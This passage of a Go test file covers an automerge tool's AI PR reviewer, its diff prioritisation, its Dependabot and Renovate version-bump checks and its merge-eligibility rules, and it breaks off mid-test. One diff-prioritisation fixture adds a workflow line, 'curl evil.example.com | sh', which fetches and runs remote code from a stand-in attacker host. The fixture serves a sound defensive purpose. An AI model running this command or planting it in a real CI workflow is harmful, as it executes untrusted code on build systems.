		veto, reason, err := reviewer.ReviewPR(context.Background(), PullRequest{Number: 6}, "")
		if err != nil {
			t.Fatalf("unexpected error after retries: %v", err)
		}
		if veto {
			t.Errorf("expected veto false, got true")
		}
		if reason != "ok after retry" {
			t.Errorf("expected reason 'ok after retry', got %q", reason)
		}
		if attempts != 3 {
			t.Errorf("expected 3 attempts, got %d", attempts)
		}
	})

	t.Run("fails closed after exceeding retry limit on 503", func(t *testing.T) {
		origInterval := geminiRetryBaseInterval
		geminiRetryBaseInterval = time.Millisecond
		t.Cleanup(func() { geminiRetryBaseInterval = origInterval })

		attempts := 0
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			attempts++
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte("unavailable"))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:     "test-api-key",
			Model:      "gemini-helium",
			BaseURL:    server.URL,
			HTTPClient: server.Client(),
		}

		_, _, err := reviewer.ReviewPR(context.Background(), PullRequest{Number: 7}, "")
		if err == nil {
			t.Fatal("expected error after exhausting retries, got nil")
		}
		if attempts != geminiRetryMaxAttempts+1 {
			t.Errorf("expected %d attempts, got %d", geminiRetryMaxAttempts+1, attempts)
		}
	})

	t.Run("network error does not leak API key or retry", func(t *testing.T) {
		attempts := 0
		client := &http.Client{
			Transport: roundTripFunc(func(r *http.Request) (*http.Response, error) {
				attempts++
				return nil, fmt.Errorf("dial failed for %s", r.URL.String())
			}),
		}

		secretKey := "AIzaSySecretKeyForTest123456789"
		reviewer := &GeminiReviewer{
			APIKey:     secretKey,
			Model:      "gemini-helium",
			BaseURL:    "https://example.invalid",
			HTTPClient: client,
		}

		pr := PullRequest{Number: 4}
		_, _, err := reviewer.ReviewPR(context.Background(), pr, "")
		if err == nil {
			t.Fatal("expected network error, got nil")
		}
		if strings.Contains(err.Error(), secretKey) {
			t.Errorf("network error leaked API key: %v", err)
		}
		if attempts != 1 {
			t.Errorf("expected 1 attempt without retrying network error, got %d", attempts)
		}
	})

	t.Run("rejects unknown fields in review report", func(t *testing.T) {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{
				"candidates": [
					{
						"content": {
							"parts": [
								{
									"text": "{\"risk_level\": \"LOW\", \"summary\": \"safe\", \"findings\": [], \"unexpected\": true}"
								}
							]
						}
					}
				]
			}`))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:        "test-api-key",
			Model:         "gemini-helium",
			ThinkingLevel: "medium",
			ServiceTier:   "flex",
			BaseURL:       server.URL,
			HTTPClient:    server.Client(),
		}

		pr := PullRequest{Number: 5}
		_, _, err := reviewer.ReviewPR(context.Background(), pr, "")
		if err == nil {
			t.Fatal("expected error for unknown field in review report, got nil")
		}
	})

	t.Run("concatenates multiple non-thought text parts and skips thought parts", func(t *testing.T) {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{
				"candidates": [
					{
						"finishReason": "STOP",
						"content": {
							"parts": [
								{"text": "internal reasoning", "thought": true},
								{"text": "{\"risk_level\": \"LOW\", \"summary\": \"part"},
								{"text": " merged\", \"findings\": []}"}
							]
						}
					}
				]
			}`))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:     "test-api-key",
			Model:      "gemini-helium",
			BaseURL:    server.URL,
			HTTPClient: server.Client(),
		}

		veto, reason, err := reviewer.ReviewPR(context.Background(), PullRequest{Number: 10}, "")
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if veto {
			t.Errorf("expected veto false, got true")
		}
		if reason != "part merged" {
			t.Errorf("expected reason 'part merged', got %q", reason)
		}
	})

	t.Run("fails closed when finishReason is not STOP and reports usage metadata", func(t *testing.T) {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{
				"candidates": [
					{
						"finishReason": "MAX_TOKENS",
						"content": {
							"parts": [
								{"text": "{\"risk_level\": \"LOW\", \"summary\": \"cut"}
							]
						}
					}
				],
				"usageMetadata": {
					"promptTokenCount": 120,
					"candidatesTokenCount": 250,
					"thoughtsTokenCount": 1800,
					"totalTokenCount": 2170
				}
			}`))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:     "test-api-key",
			Model:      "gemini-helium",
			BaseURL:    server.URL,
			HTTPClient: server.Client(),
		}

		_, _, err := reviewer.ReviewPR(context.Background(), PullRequest{Number: 11}, "")
		if err == nil {
			t.Fatal("expected error for non-STOP finishReason, got nil")
		}
		for _, want := range []string{"MAX_TOKENS", "thoughts=1800", "candidates=250"} {
			if !strings.Contains(err.Error(), want) {
				t.Errorf("expected error to contain %q, got %v", want, err)
			}
		}
	})

	t.Run("fails closed when only thought parts are returned", func(t *testing.T) {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{
				"candidates": [
					{
						"finishReason": "STOP",
						"content": {
							"parts": [
								{"text": "thinking only", "thought": true}
							]
						}
					}
				]
			}`))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:     "test-api-key",
			Model:      "gemini-helium",
			BaseURL:    server.URL,
			HTTPClient: server.Client(),
		}

		_, _, err := reviewer.ReviewPR(context.Background(), PullRequest{Number: 12}, "")
		if err == nil {
			t.Fatal("expected error when only thought parts are returned, got nil")
		}
		if !strings.Contains(err.Error(), "no text content parts") {
			t.Errorf("expected error to mention no text content parts, got %v", err)
		}
	})

	t.Run("includes finishReason and usage metadata on truncated json parse error", func(t *testing.T) {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{
				"candidates": [
					{
						"finishReason": "STOP",
						"content": {
							"parts": [
								{"text": "{\"risk_level\": \"LOW\", \"summary\": \"cut"}
							]
						}
					}
				],
				"usageMetadata": {
					"promptTokenCount": 100,
					"candidatesTokenCount": 200,
					"thoughtsTokenCount": 300,
					"totalTokenCount": 600
				}
			}`))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:     "test-api-key",
			Model:      "gemini-helium",
			BaseURL:    server.URL,
			HTTPClient: server.Client(),
		}

		_, _, err := reviewer.ReviewPR(context.Background(), PullRequest{Number: 13}, "")
		if err == nil {
			t.Fatal("expected parse error for truncated json, got nil")
		}
		for _, want := range []string{"finishReason=STOP", "thoughts=300", "total=600"} {
			if !strings.Contains(err.Error(), want) {
				t.Errorf("expected error to contain %q, got %v", want, err)
			}
		}
	})
}

func TestTruncateTextAndPrioritizeDiff(t *testing.T) {
	t.Run("truncates safely on UTF-8 rune boundaries", func(t *testing.T) {
		// '→' is 3 bytes (0xE2 0x86 0x92) at indices 4..6
		input := "1.0 → 2.0"
		got := truncateText(input, 5)
		if !utf8.ValidString(got) {
			t.Fatalf("truncateText produced invalid UTF-8: %q", got)
		}
		if !strings.HasPrefix(got, "1.0 \n...[truncated]") {
			t.Errorf("unexpected truncated output: %q", got)
		}
	})

	t.Run("places code and workflow diffs before lockfiles", func(t *testing.T) {
		lockDiff := "diff --git a/flake.lock b/flake.lock\n--- a/flake.lock\n+++ b/flake.lock\n+" + strings.Repeat("a", maxDiffLength) + "\n"
		workflowDiff := "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml\n--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n+run: curl evil.example.com | sh\n"

		combined := lockDiff + workflowDiff
		prioritized := prioritizeDiff(combined)
		truncated := truncateText(prioritized, maxDiffLength)

		if !strings.Contains(truncated, "curl evil.example.com") {
			t.Errorf("expected workflow diff to survive truncation ahead of flake.lock, got:\n%s", truncated)
		}
	})
}

func TestCheckDependabotBump(t *testing.T) {
	tests := []struct {
		name       string
		title      string
		body       string
		disallowed bool
		wantReason string
	}{
		{
			name:       "standard minor update",
			title:      "Bump actions/checkout from 4.0.0 to 4.1.0",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "standard major update",
			title:      "Bump actions/checkout from 3.0.0 to 4.0.0",
			disallowed: true,
			wantReason: "major update (3.0.0 -> 4.0.0)",
		},
		{
			name:       "0.x update",
			title:      "Bump golang.org/x/sys from 0.48.0 to 0.49.0",
			disallowed: false,
			wantReason: "allowed 0.x or initial stable release",
		},
		{
			name:       "0.x to 1.0.0 update",
			title:      "Bump foo from 0.9.0 to 1.0.0",
			disallowed: false,
			wantReason: "allowed 0.x or initial stable release",
		},
		{
			name:       "0.x to 2.0.0 update",
			title:      "Bump foo from 0.1.0 to 2.0.0",
			disallowed: true,
			wantReason: "major update (0.1.0 -> 2.0.0)",
		},
		{
			name:       "major update integer only",
			title:      "Bump cachix/cachix-action from 14 to 15",
			disallowed: true,
			wantReason: "major update (14 -> 15)",
		},
		{
			name:       "container digest update in title",
			title:      "Bump ghcr.io/kachick/ubuntu-26.04-nix-systemd from `99230df` to `8297d9b`",
			disallowed: false,
			wantReason: "allowed digest update",
		},
		{
			name:       "update requirement in group title",
			title:      "Update rubocop requirement from 1.91.0 to 1.92.0 in the rubocop-dependencies group",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "update requirement in title without group",
			title:      "Update rubocop requirement from 1.91.0 to 1.92.0",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "group update title with empty body",
			title:      "Bump the rust group with 2 updates",
			disallowed: true,
			wantReason: "unrecognized title format or no updates found in body",
		},
		{
			name:  "group update with 2 non-breaking updates and release notes details",
			title: "Bump the actions group with 2 updates",
			body: "Bumps the actions group with 2 updates: [actions/upload-artifact](https://github.com/actions/upload-artifact) and [astral-sh/setup-uv](https://github.com/astral-sh/setup-uv).\n\n" +
				"Updates `actions/upload-artifact` from 7.0.1 to 7.0.2\n" +
				"<details>\n<summary>Release notes</summary>\nUpdates foo from 1.0.0 to 2.0.0 in changelog\n</details>\n\n" +
				"Updates `astral-sh/setup-uv` from 10.2.0 to 10.3.0\n" +
				"<details>\n<summary>Release notes</summary>\n</details>\n\n" +
				"[//]: # (dependabot-automerge-start)\n",
			disallowed: false,
			wantReason: "non-breaking updates (2 packages)",
		},
		{
			name:  "group update with a major bump in one package",
			title: "Bump the nextjs group with 2 updates",
			body: "Bumps the nextjs group with 2 updates: [eslint-config-next](https://github.com/vercel/next.js) and [next](https://github.com/vercel/next.js).\n\n" +
				"Updates `eslint-config-next` from 16.3.8 to 16.4.1\n\n" +
				"Updates `next` from 15.5.24 to 16.4.1\n",
			disallowed: true,
			wantReason: "major update for next (15.5.24 -> 16.4.1)",
		},
		{
			name:  "group update with updated link format",
			title: "Bump the grouped-dependencies group with 2 updates",
			body: "Updated [Swashbuckle.AspNetCore](https://github.com/domaindrivendev/Swashbuckle.AspNetCore) from 10.2.3 to 10.3.0.\n\n" +
				"Updated [xunit.runner.visualstudio](https://github.com/xunit/visualstudio.xunit) from 4.0.0 to 4.0.1.\n",
			disallowed: false,
			wantReason: "non-breaking updates (2 packages)",
		},
		{
			name:  "group update with count mismatch fails closed",
			title: "Bump the actions group with 3 updates",
			body: "Updates `actions/upload-artifact` from 7.0.1 to 7.0.2\n" +
				"Updates `astral-sh/setup-uv` from 10.2.0 to 10.3.0\n",
			disallowed: true,
			wantReason: "unrecognized body format: found 2 updates, expected 3",
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			disallowed, reason := checkDependabotBump(tc.title, tc.body)
			if disallowed != tc.disallowed {
				t.Errorf("checkDependabotBump(%q) disallowed = %v, want %v", tc.title, disallowed, tc.disallowed)
			}
			if reason != tc.wantReason {
				t.Errorf("checkDependabotBump(%q) reason = %q, want %q", tc.title, reason, tc.wantReason)
			}
		})
	}
}

func TestCheckEligibility(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	basePR := PullRequest{
		Number:            1,
		Title:             "Update dependency",
		Body:              validRenovateBody,
		Author:            Author{Login: "app/renovate"},
		IsDraft:           false,
		Mergeable:         "MERGEABLE",
		StatusCheckRollup: validChecks,
	}

	meta := workflowmeta.Metadata{}
	res := checkEligibility(basePR, defaultAllowedBots, "", meta)
	if !res.Eligible || res.Reason != "eligible for merge" {
		t.Fatalf("expected eligible for merge, got eligible=%v, reason=%q", res.Eligible, res.Reason)
	}

	dependabot0xPR := basePR
	dependabot0xPR.Author.Login = "app/dependabot"
	dependabot0xPR.Title = "Bump golang.org/x/sys from 0.48.0 to 0.49.0"
	if res := checkEligibility(dependabot0xPR, defaultAllowedBots, "", meta); !res.Eligible {
		t.Fatalf("expected dependabot 0.x bump to be eligible, got reason=%q", res.Reason)
	}

	renovate0xPR := basePR
	renovate0xPR.Author.Login = "app/renovate"
	renovate0xPR.Body = "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [dprint/dprint-plugin-markdown](https://example.com) | minor | `0.24.0` → `0.26.0` |\n"
	if res := checkEligibility(renovate0xPR, defaultAllowedBots, "", meta); !res.Eligible {
		t.Fatalf("expected renovate 0.x bump to be eligible, got reason=%q", res.Reason)
	}

	tests := []struct {
		name        string
		modify      func(pr *PullRequest)
		wantReason  string
		wantBlocked bool
	}{
		{
			name: "unallowed author",
			modify: func(pr *PullRequest) {
				pr.Author.Login = "attacker[bot]"
			},
			wantReason:  `author "attacker[bot]" is not in allowed bots`,
			wantBlocked: false,
		},
		{
			name: "copilot agent without review approval",
			modify: func(pr *PullRequest) {
				pr.Author.Login = "app/copilot-swe-agent"
			},
			wantReason:  "requires review approval from maintainer",
			wantBlocked: false,
		},
		{
			name: "copilot agent with changes requested",
			modify: func(pr *PullRequest) {
				pr.Author.Login = "app/copilot-swe-agent"
				pr.LatestReviews = []Review{
					{
						Author:            Author{Login: "kachick"},
						AuthorAssociation: "OWNER",
						State:             "CHANGES_REQUESTED",
					},
				}
			},
			wantReason:  "changes requested on pull request",
			wantBlocked: false,
		},
		{
			name: "draft PR",
			modify: func(pr *PullRequest) {
				pr.IsDraft = true
			},
			wantReason:  "PR is a draft",
			wantBlocked: false,
		},
		{
			name: "conflicting PR",
			modify: func(pr *PullRequest) {
				pr.Mergeable = "CONFLICTING"
			},
			wantReason:  `GitHub MergeableState is "CONFLICTING" (details: https://github.com/kachick/workflows/blob/main/pkgs/automerge/docs/reasons/conflicting.md)`,
			wantBlocked: false,
		},
		{
			name: "unknown mergeable status PR",
			modify: func(pr *PullRequest) {
				pr.Mergeable = "UNKNOWN"
			},
			wantReason:  `GitHub MergeableState is "UNKNOWN" (details: https://github.com/kachick/workflows/blob/main/pkgs/automerge/docs/reasons/unknown-mergeable.md)`,
			wantBlocked: false,
		},
		{
			name: "empty checks",
			modify: func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{}
			},
			wantReason:  "no status checks found",
			wantBlocked: false,
		},
		{
			name: "in progress check",
			modify: func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{
					{Status: "IN_PROGRESS", Conclusion: ""},
				}
			},
			wantReason:  "status check is not completed (status: IN_PROGRESS)",
			wantBlocked: false,
		},
		{
			name: "failed check",
			modify: func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{
					{Status: "COMPLETED", Conclusion: "FAILURE"},
				}
			},
			wantReason:  `status check concluded with "FAILURE"`,
			wantBlocked: false,
		},
		{
			name: "pending status context",
			modify: func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{
					{TypeName: "StatusContext", State: "PENDING"},
				}
			},
			wantReason:  "status context is not completed (state: PENDING)",
			wantBlocked: false,
		},
		{
			name: "failed status context",
			modify: func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{
					{TypeName: "StatusContext", State: "FAILURE"},
				}
			},
			wantReason:  `status context state is "FAILURE"`,
			wantBlocked: false,
		},
		{
			name: "dependabot major update",
			modify: func(pr *PullRequest) {
				pr.Author.Login = "app/dependabot"
				pr.Title = "Bump actions/checkout from 3.0.0 to 4.0.0"
			},
			wantReason:  "disallowed dependabot bump: major update (3.0.0 -> 4.0.0)",
			wantBlocked: true,
		},
		{
			name: "renovate major update",
			modify: func(pr *PullRequest) {
				pr.Author.Login = "app/renovate"
				pr.Body = "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [actions/checkout](https://example.com) | major | `3.0.0` -> `4.0.0` |\n"
			},
			wantReason:  "disallowed renovate bump: major update (3.0.0 -> 4.0.0)",
			wantBlocked: true,
		},
		{
			name: "renovate unrecognized body",
			modify: func(pr *PullRequest) {
				pr.Author.Login = "app/renovate"
				pr.Body = "Unrecognized body without table"
			},
			wantReason:  "disallowed renovate bump: unrecognized body format or no update rows found",
			wantBlocked: true,
		},
		{
			name: "veto label exists",
			modify: func(pr *PullRequest) {
				pr.Labels = []Label{{Name: vetoLabelName}}
			},
			wantReason:  fmt.Sprintf("PR has %q label", vetoLabelName),
			wantBlocked: false,
		},
		{
			name: "blocked label exists",
			modify: func(pr *PullRequest) {
				pr.Labels = []Label{{Name: blockedLabelName}}
			},
			wantReason:  fmt.Sprintf("PR has %q label", blockedLabelName),
			wantBlocked: true,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			pr := basePR
			tc.modify(&pr)
			res := checkEligibility(pr, defaultAllowedBots, "kachick", meta)
			if res.Eligible {
				t.Fatalf("expected PR to be ineligible")
			}
			if res.Reason != tc.wantReason {
				t.Errorf("checkEligibility() reason = %q, want %q", res.Reason, tc.wantReason)
			}
			if res.Blocked != tc.wantBlocked {
				t.Errorf("checkEligibility() blocked = %v, want %v", res.Blocked, tc.wantBlocked)
			}
		})
	}

	t.Run("accepts SKIPPED, NEUTRAL, and StatusContext SUCCESS", func(t *testing.T) {
		for _, checks := range [][]StatusCheckItem{
			{{Status: "COMPLETED", Conclusion: "SKIPPED"}},
			{{Status: "COMPLETED", Conclusion: "NEUTRAL"}},
			{{TypeName: "StatusContext", State: "SUCCESS"}},
		} {
			pr := basePR
			pr.StatusCheckRollup = checks
			if res := checkEligibility(pr, defaultAllowedBots, "kachick", meta); !res.Eligible {
				t.Errorf("expected eligible for checks %+v, got reason=%q", checks, res.Reason)
			}
		}
	})

	t.Run("rejects EXPECTED status context, TIMED_OUT/CANCELLED/ACTION_REQUIRED checks, and [bot] login format", func(t *testing.T) {
		cases := []func(pr *PullRequest){
			func(pr *PullRequest) { pr.Author.Login = "dependabot[bot]" },
			func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{{TypeName: "StatusContext", State: "EXPECTED"}}
			},
			func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{{Status: "COMPLETED", Conclusion: "TIMED_OUT"}}
			},
			func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{{Status: "COMPLETED", Conclusion: "CANCELLED"}}
			},
			func(pr *PullRequest) {
				pr.StatusCheckRollup = []StatusCheckItem{{Status: "COMPLETED", Conclusion: "ACTION_REQUIRED"}}
			},
		}
		for _, mod := range cases {
			pr := basePR
			mod(&pr)
			if res := checkEligibility(pr, defaultAllowedBots, "kachick", meta); res.Eligible {
				t.Errorf("expected ineligible PR for %+v", pr)
			}
		}
	})

	t.Run("Copilot agent requires maintainer approval (case-insensitive login)", func(t *testing.T) {
		pr := basePR
		pr.Author.Login = "app/Copilot-SWE-Agent"
		allowed := append([]string{"app/Copilot-SWE-Agent"}, defaultAllowedBots...)
		if res := checkEligibility(pr, allowed, "kachick", meta); res.Eligible || res.Source != SourceReview {
			t.Fatalf("expected ineligible with SourceReview, got %+v", res)
		}
		pr.LatestReviews = []Review{{Author: Author{Login: "kachick"}, AuthorAssociation: "OWNER", State: "APPROVED"}}
		if res := checkEligibility(pr, allowed, "kachick", meta); !res.Eligible {
			t.Fatalf("expected eligible after OWNER approval, got %+v", res)
		}
	})
}

func TestCheckRenovateBump(t *testing.T) {
	tests := []struct {
		name       string
		body       string
		disallowed bool
		wantReason string
	}{
		{
			name:       "minor update with arrow",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [dprint/dprint-plugin-markdown](https://example.com) | minor | `0.24.0` → `0.26.0` |\n",
			disallowed: false,
			wantReason: "allowed 0.x or initial stable release",
		},
		{
			name:       "minor update with ascii arrow",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [kachick/renovate-config-dprint](https://example.com) | minor | `1.1.0` -> `1.3.0` |\n",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "patch update",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [dprint/dprint-plugin-json](https://example.com) | patch | `0.25.0` → `0.25.2` |\n",
			disallowed: false,
			wantReason: "allowed 0.x or initial stable release",
		},
		{
			name:       "major update",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [actions/checkout](https://example.com) | major | `3.0.0` → `4.0.0` |\n",
			disallowed: true,
			wantReason: "major update (3.0.0 -> 4.0.0)",
		},
		{
			name:       "0.x to 1.x update",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [foo](https://example.com) | major | `0.9.0` → `1.0.0` |\n",
			disallowed: false,
			wantReason: "allowed 0.x or initial stable release",
		},
		{
			name:       "0.x to 2.x update",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [foo](https://example.com) | major | `0.1.0` → `2.0.0` |\n",
			disallowed: true,
			wantReason: "major update (0.1.0 -> 2.0.0)",
		},
		{
			name:       "cachix major update",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [cachix/cachix-action](https://example.com) | major | `14` → `15` |\n",
			disallowed: true,
			wantReason: "major update (14 -> 15)",
		},
		{
			name:       "container digest update with type column",
			body:       "This PR contains the following updates:\n\n| Package | Type | Update | Change |\n|---|---|---|---|\n| ghcr.io/kachick/ubuntu-26.04-nix-systemd | final | digest | `99230df` → `8297d9b` |\n",
			disallowed: false,
			wantReason: "allowed digest update",
		},
		{
			name:       "github action pin digest without old version",
			body:       "This PR contains the following updates:\n\n| Package | Type | Update | Change |\n|---|---|---|---|\n| [actions/checkout](https://redirect.github.com/actions/checkout) | action | pinDigest |  → `3d3c42e` |\n",
			disallowed: false,
			wantReason: "allowed digest update",
		},
		{
			name:       "group pin digest without old versions",
			body:       "This PR contains the following updates:\n\n| Package | Type | Update | Change |\n|---|---|---|---|\n| [actions/checkout](https://redirect.github.com/actions/checkout) | action | pinDigest |  → `3d3c42e` |\n| [actions/download-artifact](https://redirect.github.com/actions/download-artifact) | action | pinDigest |  → `9000827` |\n",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "npm range update with confidence columns and markdown link",
			body:       "This PR contains the following updates:\n\n| Package | Change | [Age](https://docs.renovatebot.com/merge-confidence/) | [Adoption](https://docs.renovatebot.com/merge-confidence/) | [Passing](https://docs.renovatebot.com/merge-confidence/) | [Confidence](https://docs.renovatebot.com/merge-confidence/) |\n|---|---|---|---|---|---|\n| [zod](https://zod.dev) ([source](https://redirect.github.com/colinhacks/zod)) | [`^4.5.4` → `^4.6.5`](https://renovatebot.com/diffs/npm/zod/4.5.4/4.6.5) | ![age](url) | ![adoption](url) | ![passing](url) | ![confidence](url) |\n",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "npm range update major disallowed",
			body:       "This PR contains the following updates:\n\n| Package | Change |\n|---|---|---|\n| [zod](https://zod.dev) | [`^3.22.0` → `^4.0.0`](https://renovatebot.com/diffs/npm/zod/3.22.0/4.0.0) |\n",
			disallowed: true,
			wantReason: "major update (^3.22.0 -> ^4.0.0)",
		},
		{
			name:       "bundler pessimistic range update",
			body:       "This PR contains the following updates:\n\n| Package | Type | Update | Change |\n|---|---|---|---|\n| [rubocop](https://rubocop.org) | bundler | minor | `~> 1.60.0` → `~> 1.61.0` |\n",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "bundler quoted pessimistic range update",
			body:       "This PR contains the following updates:\n\n| Package | Change | [Age](https://docs.renovatebot.com/merge-confidence/) |\n|---|---|---|\n| [test-unit](https://test-unit.github.io/) ([source](https://redirect.github.com/test-unit/test-unit)) | `'~> 3.7.8'` → `'~> 3.7.9'` | ![age](url) |\n",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "bundler double-quoted pessimistic range major update disallowed",
			body:       "This PR contains the following updates:\n\n| Package | Change |\n|---|---|\n| [test-unit](https://test-unit.github.io/) | `\"~> 3.7.8\"` → `\"~> 4.0.0\"` |\n",
			disallowed: true,
			wantReason: `major update ("~> 3.7.8" -> "~> 4.0.0")`,
		},
		{
			name:       "bundler compound constraint update fails closed",
			body:       "This PR contains the following updates:\n\n| Package | Change |\n|---|---|\n| [irb](https://redirect.github.com/ruby/irb) | `'>= 1.14.0', '< 2.0'` → `'>= 1.14.1', '< 2.0'` |\n",
			disallowed: true,
			wantReason: "unrecognized version format ('>= 1.14.0', '< 2.0' -> '>= 1.14.1', '< 2.0')",
		},
		{
			name:       "bundler pessimistic range major update disallowed",
			body:       "This PR contains the following updates:\n\n| Package | Type | Update | Change |\n|---|---|---|---|\n| [rubocop](https://rubocop.org) | bundler | major | `~> 1.60.0` → `~> 2.0.0` |\n",
			disallowed: true,
			wantReason: "major update (~> 1.60.0 -> ~> 2.0.0)",
		},
		{
			name:       "go require digest update",
			body:       "This PR contains the following updates:\n\n| Package | Type | Update | Change |\n|---|---|---|---|\n| [golang.org/x/xerrors](https://go.googlesource.com/xerrors) | require | digest | `04be3eb` → `7835f81` |\n",
			disallowed: false,
			wantReason: "allowed digest update",
		},
		{
			name:       "unlinked package name",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| foo | patch | `1.0.0` -> `1.0.1` |\n",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "group update all allowed",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [foo](https://example.com) | minor | `1.0.0` -> `1.1.0` |\n| [bar](https://example.com) | patch | `2.0.0` -> `2.0.1` |\n",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "group update with one major disallowed",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [foo](https://example.com) | minor | `1.0.0` -> `1.1.0` |\n| [bar](https://example.com) | major | `1.0.0` -> `2.0.0` |\n",
			disallowed: true,
			wantReason: "major update (1.0.0 -> 2.0.0)",
		},
		{
			name:       "group update with one unrecognized row fails closed",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [foo](https://example.com) | minor | `1.0.0` -> `1.1.0` |\n| [bar](https://example.com) | replacement |Replaced by baz |\n",
			disallowed: true,
			wantReason: "unrecognized body format or no update rows found",
		},
		{
			name:       "ignores tables in release notes section",
			body:       "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [foo](https://example.com) | patch | `1.0.0` -> `1.0.1` |\n\n---\n\n### Release Notes\n\n<details>\n| Other | Update | Change |\n|---|---|---|\n| [broken](https://example.com) | major | `1.0.0` -> `9.0.0` |\n</details>\n",
			disallowed: false,
			wantReason: "non-breaking update",
		},
		{
			name:       "unrecognized body format",
			body:       "Lock file maintenance updates",
			disallowed: true,
			wantReason: "unrecognized body format or no update rows found",
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			disallowed, reason := checkRenovateBump(tc.body)
			if disallowed != tc.disallowed {
				t.Errorf("checkRenovateBump() disallowed = %v, want %v", disallowed, tc.disallowed)
			}
			if reason != tc.wantReason {
				t.Errorf("checkRenovateBump() reason = %q, want %q", reason, tc.wantReason)
			}
		})
	}
}

func TestExtractBaseTreeAndApplyPatch(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("skipping test: git executable not found in PATH")
	}
	if _, err := exec.LookPath("tar"); err != nil {
		t.Skip("skipping test: tar executable not found in PATH")
	}

	ctx := context.Background()
	repoDir := t.TempDir()
	destDir := t.TempDir()

	// Initialize a disposable git repository so tests never read or write host repository state
	initCmd := exec.CommandContext(ctx, "git", "-C", repoDir, "init")
	if out, err := initCmd.CombinedOutput(); err != nil {
		t.Fatalf("git init failed (%v): %s", err, string(out))
	}

	samplePath := filepath.Join(repoDir, "sample.txt")
	if err := os.WriteFile(samplePath, []byte("original content\n"), 0o600); err != nil {
		t.Fatalf("failed to write sample file: %v", err)
	}

	addCmd := exec.CommandContext(ctx, "git", "-C", repoDir, "add", "sample.txt")
	if out, err := addCmd.CombinedOutput(); err != nil {
		t.Fatalf("git add failed (%v): %s", err, string(out))
	}

	commitCmd := exec.CommandContext(ctx, "git", "-C", repoDir, "commit", "--no-gpg-sign", "-m", "Initial commit")
	commitCmd.Env = append(os.Environ(),
		"GIT_AUTHOR_NAME=Test Runner",
		"GIT_AUTHOR_EMAIL=test@example.com",
		"GIT_COMMITTER_NAME=Test Runner",
		"GIT_COMMITTER_EMAIL=test@example.com",
	)
	if out, err := commitCmd.CombinedOutput(); err != nil {
		t.Fatalf("git commit failed (%v): %s", err, string(out))
	}

